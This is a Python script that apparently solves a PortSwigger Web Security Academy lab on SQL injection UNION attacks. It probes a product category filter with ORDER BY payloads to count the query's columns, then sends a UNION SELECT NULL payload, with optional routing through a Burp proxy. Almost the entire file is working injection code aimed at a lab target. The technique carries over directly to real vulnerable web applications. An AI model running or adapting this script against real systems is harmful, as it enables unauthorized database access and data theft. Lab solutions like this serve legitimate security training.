# python sql_injection_solution_7.py -t https://0a760017045768b280e70d1b00e7000e.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def find_column(self):
        i = 1
        while True:
            sqli_payload = f"Accessories' ORDER BY {i} --"
            url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
            url = self.url + f'/filter?category={url_encode_sqli_payload}'
            print(f"[-] DEBUG: {url}")
            res = self.session.get(url)
            if res.status_code == 500:
                num_column = i - 1
                return num_column
            i += 1

    def exploit(self):
        num_column = self.find_column()
        print(f"[*] Found {num_column} in query")

        sqli_payload = f"Accessories' UNION SELECT {', '.join(['NULL'] * num_column)} --"
        url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")
        res = self.session.get(url)

        return res.text

def main():
    parser = argparse.ArgumentParser(description="Lab: SQL injection UNION attack, determining the number of columns returned by the query")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)

    results = exploit_bot.exploit()
    print(f"\n[*] Results exploit")
    print(results)

if __name__ == "__main__":
    main()
